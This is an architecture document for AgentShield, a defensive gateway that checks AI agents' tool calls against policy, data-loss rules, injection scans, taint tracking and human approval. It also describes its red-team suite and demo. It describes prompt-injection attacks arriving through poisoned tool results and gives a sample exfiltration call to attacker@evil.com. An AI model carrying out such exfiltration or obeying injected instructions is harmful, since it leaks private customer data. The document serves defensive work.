# AgentShield architecture

## The idea in one paragraph

AI agents act through tools (send email, issue refund, query the CRM). Attacks
come **in** through tool results (a poisoned email tells the agent to leak
data) and damage goes **out** through tool arguments
(`send_email(to="attacker@evil.com", body=<customer list>)`). AgentShield sits
on the tool path, so one gateway sees both directions. The agent never holds
real tool credentials; it only holds an AgentShield API key.

## Components

```
                    ┌──────────────────────── AgentShield ────────────────────────┐
 AI agent ─────────►│ FastAPI gateway (backend/, port 8700)                       │──► Tools
 Bearer as_...      │   8-step pipeline · policy files · red-team runner          │    (mock services in
                    │                                │                            │     backend/app/tools)
 Operator ─────────►│ Dashboard (frontend/, React)   │  SQLite (dev) / Postgres   │
 browser :5180/8780 │   /api/* proxied to gateway ───┘  (agents, policies, audit, │
                    │                                    approvals, tool pins)    │
                    └─────────────────────────────────────────────────────────────┘
                                  │ optional
                                  ▼
                            Slack webhook (owner alerts)
```

## Request pipeline (one tool call)

```
 Agent ──POST /v1/tools/call──►  AgentShield gateway  ──►  Tools (CRM, email, refunds, tickets, web, devops)
                                 1 Authenticate
                                 2 Circuit breaker
                                 3 Policy engine (YAML, default-deny)
                                 4 Argument guard (DLP)
                                   ── taint check (session + agent window) ──
                                 5 Approval gate (human in the loop)
                                 6 Execute tool (tool-description pin checked first)
                                 7 Result guard (prompt-injection scan + spotlighting)
                                 8 Audit log (SHA-256 / HMAC-SHA256 hash chain)
 Agent ◄── result wrapped in <untrusted_data> ──┘
```

All paths are relative to `backend/app/`.

| Step | `Gateway` helper | Code | Outcome |
|---|---|---|---|
| 1 Authenticate | (route dependency) | `gateway/auth.py`, `core/security.py` | API key → agent, owner, tier; 401 otherwise |
| 2 Circuit breaker | `_breaker_step` | `gateway/breaker.py` | frozen agent → blocked (steps 3-5 shown as skip); shows `closed (n/limit)`; trips after a block |
| 3 Policy engine | `_policy_step` | `gateway/policy.py`, `schemas/policy.py` | allow / deny / needs approval; may cap rows; non-finite numbers and ambiguous URLs fail closed |
| 4 Argument guard | `_dlp_step` | `gateway/guards/dlp.py`, `core/checksums.py` | PII, secrets, exfiltration patterns in values and keys → blocked |
| (taint) | `_taint_check` | `gateway/taint.py` | the agent received a result scoring ≥ 0.5 earlier in this session or within `taint.window_min` (30) in any session → outbound calls need approval or are denied |
| 5 Approval gate | `_approval_step`, `_hold_for_approval` | `gateway/approvals.py` | high-risk → `pending_approval` (`ap_...`), expires after 30 min; approvals are claimed atomically and re-check the current policy |
| 6 Execute | `_execute` | `gateway/pins.py`, `tools/registry.py`, `tools/handlers.py` | changed description → blocked (`tool_pin`); else run the tool |
| 7 Result guard | `_result_guard` | `gateway/guards/injection.py`, `gateway/spotlight.py` | score, flag (≥ 0.5), quarantine (≥ 0.97), wrap in `<untrusted_data>` |
| 8 Audit | `_record` | `gateway/audit.py` | hash-chained record of the decision and every step; DLP findings in the arguments stored as `[REDACTED:<type>]` |

The orchestration of all steps lives in `gateway/pipeline.py`:
`_pre_execution()` calls the helpers for steps 2 to 5 in order, and
`call_tool()` / `execute_approved()` share the step 6 to 8 helpers. Step names
and numbers are fixed in `gateway/steps.py`. Owner alerts (flagged
injection, approval needed, agent frozen) go through `gateway/notifier.py`
(WARNING log, plus Slack if `AGENTSHIELD_SLACK_WEBHOOK_URL` is set; inside
a throw-away gateway they are logged at INFO and nobody is alerted).

The response always contains the decision, the deciding layer, the reasons
and all 8 steps. The decision's layer is the **first** layer that failed;
DLP still runs after a policy deny so the replay shows every reason. The
policy simulator (`POST /v1/policy/simulate`) runs the same steps 2 to 5
code path in dry-run mode, except taint (a dry run has no call history).
`Gateway.precheck`, used by the playground, is the same dry run *with*
taint for a given session.

Exact request and response shapes: [api-contract.md](api-contract.md).
Step-by-step developer notes: [../backend/README.md](../backend/README.md).

## Data stores

| Store | Used for |
|---|---|
| SQLite (local dev, tests) / PostgreSQL 16 (Docker) | agents, policy versions, audit chain, approvals, tool pins (`db/models.py`) |
| In-process memory | mock tool data (`tools/mock_data.py`), rate-limit windows, tool registry (Redis is a planned upgrade for rate limits) |
| `backend/redteam/reports/latest.json` | latest red-team report (gitignored) |

Tables are created with `create_all` at start-up; Alembic migrations are
planned.

## Dashboard

React 18 + Vite + TypeScript + Tailwind in `frontend/`. Eight screens:
Live demo and Playground (dev/test backends only), Overview, Session
replay, Approvals, Agents & policies, Red-team & evals, Architecture. It
calls only relative `/api/*` URLs; the Vite dev server (port 5180) or nginx
in Docker (port 8780) proxies them to the gateway.
Details: [../frontend/README.md](../frontend/README.md).

**Theming (light and dark).** The colours are CSS variables, so one set of
dark values re-colours every screen without `dark:` classes on each
component (paths from the repository root):

| Part | What it does | Code |
|---|---|---|
| Palette | the `zinc`, `blue`, `red`, `emerald` and `amber` scales and `white` are `rgb(var(--color-...) / <alpha-value>)`, so class names and opacity modifiers stay the same; light values are generated from Tailwind's default palette (light mode is unchanged) | `frontend/tailwind.config.js` |
| Dark values | a `:root.dark` block, tuned by role (`white` = card, `zinc-100`/`50` = page and wells, `zinc-500..950` = text; accent scales mirrored); `color-scheme` follows the theme | `frontend/src/index.css` |
| No white flash | a small blocking, same-origin script in `<head>` sets the `dark` class before the first paint (works under `script-src 'self'`) | `frontend/public/theme-init.js` |
| Preference | Light / Dark / System, stored in `localStorage` (`agentshield.theme`), follows OS changes and other tabs live; default System | `frontend/src/hooks/useTheme.ts`, `frontend/src/components/ThemeToggle.tsx` (sidebar footer) |

Accents and text were measured against WCAG AA on the dark card; the rules
for new components (themed palettes only, no hex or inline colours) are in
the frontend README, "Theming and dark mode".

## Live demo (dev/test only)

A presentation feature, not part of the protection itself. Contract:
[api-contract.md](api-contract.md) section 8; presenter script:
[demo-script.md](demo-script.md).

```
 Dashboard /demo ──POST /v1/demo/scenarios/{id}/run──► app/demo/runner.py
                                                          │
                     protected: false                     │   protected: true
            ┌─────────────────────────────────────────────┴──────────────────────────┐
            ▼                                                                         ▼
 app/isolated.py: throw-away app,                               the real Gateway of this app:
 in-memory SQLite, own mock world,                              fresh session demo-<short>-<hex>,
 every layer off (the red-team                                  agent unfrozen and tools restored
 "No protection" row). Damage is                                first (audited, actor "demo");
 real but discarded; nothing is                                 calls appear in events, replay,
 audited.                                                       approvals
            └──────────────► verdict + impact measured from the mock world ◄─────────┘
```

| Part | What it does | Code |
|---|---|---|
| Scenarios | four scripted attacks as data: agent, story, hidden attack text, ordered tool calls, which step is the attacker's goal | `demo/scenarios.py` |
| Runner | plays a scenario, measures the damage (emails leaving `company.com` and the records they carry, refunds, deletions, exports, a tampered tool that ran), builds the verdict and per-step evidence (redacted argument previews, revealed hidden text, `approval_id` for held calls) | `demo/runner.py` |
| Isolated gateway | throw-away app shared with the red-team runner; its long-lived form `IsolatedGateway` serves the playground's sandboxes | `isolated.py` |
| Scanner | runs the injection guard and DLP on any text without calling a tool; returns counts, never matched values | `demo/scan.py` |
| Reset | one transaction: delete approvals, audit entries, policy versions, pins and agents, re-seed, start a new chain with `admin.demo_reset`; in memory: restore tools, reset the mock world and rate limits | `demo/reset.py` |
| Routes | mounted only when `AGENTSHIELD_ENVIRONMENT` is `dev` or `test`, behind the optional admin token | `api/routes/demo.py`, `main.py` |
| Launcher | Docker up, health wait, reset, red-team run, open `/demo` | `../../scripts/demo.ps1` |

Design rules: the unprotected run must never touch the real database,
audit chain, approvals or mock world, and its log lines are tagged
`isolated=True`; only one protected run or reset runs at a time
(`runner.exclusive_demo()`, others get 409), and audit locks are always
taken in the same order (`audit.chain_locked()`); a protected run's clean
slate unfreezes the agent, resets its breaker count (`admin.breaker_reset`)
and restores tools, but never resets taint (if leftover taint changed a
call, the verdict says so); the reset changes in-memory state only after
its database transaction committed; each step's evidence says whether it
was hidden or merely suspicious (`evidence_kind`); the scenarios are
scripts, like `demo_agent/`, so every run is reproducible.

## Playground (dev/test only)

A trust-building tool, not part of the protection itself: a manager or a
judge sends any tool call as any agent, sees each checkpoint's decision in
one plain sentence, switches layers off to see what each one stops, and
runs real-life cases. Contract: [api-contract.md](api-contract.md)
section 9; presenter script: [demo-script.md](demo-script.md) section 4.

```
 Dashboard /playground ──POST /v1/playground/call──► app/playground/runner.py
                                                        │  unknown agent/tool -> 404,
                                                        │  bad arguments -> readable 422
       every layer on and no sandbox flag               │        any layer off, or "sandbox": true
            ┌───────────────────────────────────────────┴────────────────────────────────┐
            ▼                                                                            ▼
 the real Gateway of this app                                the session's IsolatedGateway
 (Gateway.call_tool, without the agent's key;                (playground/sessions.py, isolated.py):
  step 1 = "playground acts as <agent> (dev only)")          sync_from_real() first, then this call's
 audited; live events, replay, approvals,                    layer switches; own in-memory database
 taint and breaker are the real ones                         and mock world; never in the real audit log
            └────────► playground/explain.py: one sentence per checkpoint + summary ◄────────┘
                                   (+ what all layers on would have done)
```

| Part | What it does | Code |
|---|---|---|
| Catalog | agents and their allowed tools from each agent's **active** policy, tools with parameters and example arguments from the registry (current description, so a rug pull shows), the 7 switchable layers with `enabled` from the real settings, the 8 checkpoints; one plain sentence each | `playground/catalog.py`, `tools/registry.py` (`ToolParam`, `validate_arguments`) |
| Runner | validates, routes the call (real or sandbox), mirrors the real system into the sandbox, works out the would-be outcome | `playground/runner.py` |
| Sessions | one `IsolatedGateway` per playground session id, so calls chain (taint, breaker, approvals) | `playground/sessions.py`, `isolated.py` |
| Explanations | one sentence per step from what really happened: the step's status and detail, the call's reasons (data types, counts, injection signals) and the agent's policy ("support-bot may only email company.com addresses, and evil.com is outside.") | `playground/explain.py` |
| Presets | 9 real-life cases (1-3 calls each) with `expected_decision` per call; the tests run every preset on a fresh gateway | `playground/presets.py`, `tools/mock_data.py` |
| Routes | mounted only for `dev`/`test`, behind the optional admin token; the sandbox store lives on `app.state.playground` and the app's shutdown closes every sandbox | `api/routes/playground.py`, `main.py` |
| Screen | form, layer switches, animated checkpoint cards, verdict and "would have been" callout, cases with "Expected vs what happened" | `../../frontend/src/pages/PlaygroundPage.tsx`, `../../frontend/src/components/playground/` |

**Where a call runs.** Every layer on and no `sandbox` flag: the real
gateway, acting as the agent without its API key, so the call is real
(audit log, replay, approvals, breaker counts, taint). Any layer off: the
session's sandbox, because switching a layer off on the real gateway would
weaken it for every agent and an attack that now succeeds would really
"email" data. `sandbox: true`: the sandbox with every layer on, used by the
real-life cases so they are repeatable and never taint or freeze a real
agent. One session id may serve both kinds of call, but the two histories
stay separate.

**What the sandbox copies from the real system**, before every call
(`sync_from_real`):

| State | Call with a layer off | `sandbox: true` (cases) |
|---|---|---|
| Agents and their active policies | copied | copied |
| Tool descriptions changed by a rug pull | copied | copied |
| Tool pins (hash, who pinned, when) | copied, after the descriptions, so description and pin always come from the same place | copied |
| A real freeze | copied, one way only: the kill switch is never a toggle away, and a sandbox never unfreezes | **not** copied: a rehearsal must not inherit an earlier rehearsal's freeze |
| Violation history (breaker counts), taint, approvals | never copied: only the sandbox session's own calls count | never copied |
| Server layer settings (`AGENTSHIELD_ENABLE_*`) | do not apply: the sandbox runs exactly the playground's switches | same |

**Sandbox store.** At most 20 sessions; opening one more closes the least
recently used. A session unused for 30 minutes is closed, lazily: idle
sessions are swept the next time any session is looked up (no background
timer). A global lock guards only the session map; each session has its
own lock for the whole call (its in-memory database is one connection);
opening a gateway (about 100 ms) happens outside the global lock; closing
waits for a call in flight. Real-gateway calls take no playground lock,
and like a real agent they do not take the live demo's lock either.

**"What would all layers have done?"** For a call with layers off, the
runner answers without executing anything twice and without touching real
state: before the call, `Gateway.precheck` runs steps 2-5 as a dry run
(with taint, rate limits only peeked) on an all-layers-on view of the same
sandbox and session history; the pin check only reads (`pin_status`); the
result guard (step 7) is applied to the output the call already received.
The answer is reported as `blocked_by_disabled_layer_would_be`,
`would_be_step` and `would_be_outcome` (`blocked`, `held` or `flagged`; the
layer alone does not decide the verb, because taint can hold or block).
Limitation: the dry run sees the session as it happened with the layers
off, so a poisoned email read with the injection guard off left no taint
behind for later calls.

Design rules:

- **Never weaken the real system.** A switched-off layer only ever exists
  in a sandbox; the real gateway always runs with its configured layers.
- **Never claim a check that did not happen.** Switched-off checkpoints are
  drawn dashed and say "Switched off"; a layer disabled in the server
  settings is shown locked and is named in the summary ("Allowed with
  Argument guard (DLP) switched off in the server settings."); a sandbox
  says the owner "would be alerted (not in this sandbox)"; the "outgoing
  messages are restricted" consequence is stated only when taint is
  actually on for that agent; a failed step never gets generic filler.
- **Real calls look like real calls**: an ordinary gateway call, marked
  "playground acts as <agent> (dev only)" in step 1 and in the audit log,
  and "Sent from the playground" on a held call.
- **Sandbox noise stays out of the real log's alarms**: lines are tagged
  `isolated=True`, owner notifications from a sandbox are logged at INFO
  (nobody is alerted), and the would-be dry check does not log the
  rug-pull warning a second time.
- **Cases are repeatable**: every case runs in a fresh sandbox with every
  protection on; the tests check that every preset, run twice, gives its
  `expected_decision` each time and leaves the real audit log, agents,
  taint and mock world untouched.

## Modules and status

| # | Module | Status | Main code |
|---|---|---|---|
| M1 | Mock services + demo attack scenario | **Done** (scripted demo agent, the live demo with four side-by-side scenarios, and the playground with 9 real-life cases; a real LLM agent loop is planned) | `tools/`, `demo/`, `playground/`, `../demo_agent/run_scenario.py` |
| M2 | Gateway core + agent registry | **Done** (prod start-up checks; key rotation / revocation planned, freeze is the cut-off) | `gateway/pipeline.py`, `gateway/auth.py`, `api/routes/agents.py`, `core/config.py` |
| M3 | YAML policy engine | **Done** (OPA/Rego comparison and token budgets planned) | `gateway/policy.py`, `schemas/policy.py`, `../policies/` |
| M4 | Injection guard | **Partly done**: rules, hidden-text reveal, spotlighting, quarantine, taint; classifier hook exists but no model is trained or evaluated; LLM judge is an interface only | `gateway/guards/injection.py`, `gateway/spotlight.py`, `gateway/taint.py` |
| M5 | DLP guard | **Done** with regex + checksum detectors (Presidio planned) | `gateway/guards/dlp.py` |
| M6 | Human approval gate | **Done** in the dashboard (atomic claim, policy re-check); Slack gets alerts only (Approve/Deny buttons planned); approver names unverified until SSO | `gateway/approvals.py`, `api/routes/approvals.py` |
| M7 | Circuit breaker + kill switch | **Done** | `gateway/breaker.py` |
| M8 | Hash-chained audit log + session replay | **Done**: SHA-256 chain, HMAC-SHA256 with `AGENTSHIELD_AUDIT_HMAC_KEY`, DLP redaction (external anchoring of the chain head planned) | `gateway/audit.py`, `api/routes/sessions.py` |
| M9 | Dashboard | **Done** (8 screens incl. Live demo and Playground, presenter mode, light / dark / system theme) | `frontend/src/` |
| M10 | Red-team suite + ablation runner + CI gate | **Done** for the custom suite (31 attacks, 22 benign, 44 injection samples; reports ASR, Held, utility, FPR, p95); AgentDojo / InjecAgent and a load test planned | `../redteam/`, `.github/workflows/ci.yml` |
| M11 | MCP proxy mode | **Started**: tool-description pinning done; the proxy itself is planned | `gateway/pins.py` |
| – | Packaging | **Done** for local use: Dockerfiles and docker-compose verified with Docker Desktop on Windows (compose, Postgres 16), ports on loopback only by default, auto-restart under an init process; one-command demo launcher; CI done; cloud deployment planned | `Dockerfile`s, `docker-compose.yml`, `../../scripts/demo.ps1` |

## Additions beyond the original plan

| Addition | What it does | Code |
|---|---|---|
| **Taint tracking** | once the agent receives a result whose injection score reaches the flag threshold (whatever the call's decision, so approved calls count too), its outbound (`external_comm`) calls follow `taint.on_flagged_result`: `require_approval` (default), `deny` or `off`. It applies for the rest of that session and in any session for `taint.window_min` minutes (default 30), because session ids are chosen by the agent. With the approval gate disabled, taint fails closed (blocks). The simulator does not evaluate taint. This breaks the lethal trifecta at run time, not only on paper. | `gateway/taint.py` |
| **Lethal-trifecta analyser** | each tool declares capabilities (`private_data`, `untrusted_input`, `external_comm`, plus `financial`, `destructive`); every agent gets a 0 to 3 score from its policy's tools, shown on the Overview and Agents screens | `tools/registry.py` (`compute_trifecta`) |
| **Tool-description pinning (rug-pull detection)** | SHA-256 of each description pinned on first start; a changed description blocks the tool until re-pinned; `POST /v1/dev/tools/{name}/tamper` simulates a rug pull in dev/test | `gateway/pins.py`, `seed.py` |
| **Policy simulator** | dry-run a tool call against an agent's policy (steps 2 to 5) without executing it or using up the rate limit | `gateway/pipeline.py` (`simulate`), `api/routes/policy.py` |
| **Monitor (shadow) mode** | `AGENTSHIELD_ENFORCEMENT_MODE=monitor` records what *would* have been blocked (`[monitor] would block: ...`) without blocking, for safe roll-out. A frozen agent is still blocked. | `gateway/pipeline.py` |
| **Ablation runner** | the red-team suite runs once per layer configuration and reports ASR / Held / utility / FPR / p95 latency per row, plus detector precision / recall / F1; `--max-asr 0` is the CI gate | `../redteam/runner.py` |

## Security design rules

- **Default deny.** Anything not allowed by a policy is blocked.
- **Fail closed.** Unknown tools, unparseable amounts, expired approvals and
  taint without an approval gate all end in "no".
- **The kill switch always wins**, in every mode and toggle combination.
- **No secrets or PII in logs.** DLP reports types and counts, keys are shown
  by prefix only, the Slack webhook URL is never logged, and the audit log
  stores DLP findings redacted.
- **Safe by default in prod.** `AGENTSHIELD_ENVIRONMENT=prod` refuses to start
  without an admin token or with demo seeding, and warns without an audit
  HMAC key.
- **Untrusted text stays text**, both for the agent (spotlighting) and in the
  dashboard (no `innerHTML`).

Threats, mitigations and residual risks: [threat_model.md](threat_model.md).
